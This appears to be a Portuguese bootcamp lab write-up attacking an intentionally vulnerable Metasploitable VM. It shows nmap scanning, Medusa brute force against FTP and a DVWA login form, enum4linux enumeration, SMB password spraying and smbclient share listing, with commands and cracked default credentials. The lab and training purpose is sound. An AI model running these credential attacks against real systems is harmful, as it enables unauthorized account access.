# Desafio de Cibersegurança — DIO em parceria com o banco Santander

Segue os registros do meu passo a passo par a realização do Desafio, descrevendo o que realizei os meus erros, e no final com possiveis mitigações para estas brechas.
Obs. Irei me referir a Virtual Machine metasploitable apenas como VM.


## 1. Reconhecimento e Varredura de Rede

Após iniciar a VM e realizar o login local, identifiquei o endereço IP do alvo: `192.168.56.101`.

### Teste de conectividade
No Kali Linux, validei a comunicação com a VM utilizando o comando e tendo como retorno:

```bash
ping -c 4 192.168.56.101

PING 192.168.56.101 (192.168.56.101) 56(84) bytes of data.
64 bytes from 192.168.56.101: icmp_seq=1 ttl=64 time=0.407 ms
64 bytes from 192.168.56.101: icmp_seq=2 ttl=64 time=0.396 ms
64 bytes from 192.168.56.101: icmp_seq=3 ttl=64 time=0.378 ms
64 bytes from 192.168.56.101: icmp_seq=4 ttl=64 time=0.397 ms

--- 192.168.56.101 ping statistics ---
4 packets transmitted, 4 received, 0% packet loss, time 3053ms

```
Realizando a Varredura de portas com Nmap em minha primeira tentativa, apontei por engano para o IP 192.168.56.102, retornando apenas portas filtradas e retornando no-response:

```Bash
All 426 scanned ports on 192.168.56.102 are in ignored states.
Not shown: 426 filtered tcp ports (no-response)
```

Corrigindo para o IP real da VM (192.168.56.101), identifiquei diversos serviços ativos e portas abertas:

```bash nmap -sV -p 20-445 192.168.56.101

PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
23/tcp  open  telnet      Linux telnetd
25/tcp  open  smtp        Postfix smtpd
53/tcp  open  domain      ISC BIND 9.4.2
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
111/tcp open  rpcbind     2 (RPC #100000)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
Service Info: Host: metasploitable.localdomain; OSs: Unix, Linux

```

### Teste de Acesso e Brute Force via FTP

Tentei conectar diretamente via FTP utilizando o usuário kali, mas o acesso foi negado (530 Login incorrect).

Para automatizar os testes, criei as listas users.txt e pass.txt e executei o Medusa contra o serviço FTP:

```bash medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6

ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]

Credencial encontrada: msfadmin / msfadmin
```

### Automação de Login Web (DVWA)

Reaproveitando as wordlists criadas anteriormente, configurei o Medusa para testar combinações no formulário de autenticação da aplicação web DVWA:

```bash Bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
(Nota: o Medusa exibiu avisos de sintaxe nos parâmetros -m devido ao espaçamento no comando, mas processou as requisições e validou o acesso).
```

Credencial utilizada para login: admin / password

### Enumeração SMB e Password Spraying

Coletando de informações com Enum4linux, eu mapeei usuários e compartilhamentos ativos na rede salvando a saída completa no arquivo enum4_output.txt:


```Bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

## Password Spraying com Medusa

Com base nos usuários identificados, gerei listas específicas para o serviço SMB:

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

Executei o ataque controlando o número de threads e tempo entre tentativas:

```bash medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
Plaintext
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

### Validação de acesso com smbclient

Para confirmar a validade da credencial (msfadmin / msfadmin), listei os diretórios compartilhados na VM:

```bash smbclient -L //192.168.56.101 -U msfadmin
Plaintext
        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!:wq:
        opt             Disk      
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        msfadmin        Disk      Home Directories
```

Com o acesso validado nos três vetores (FTP, Web e SMB), finalizei todas as etapas propostas pelo desafio.
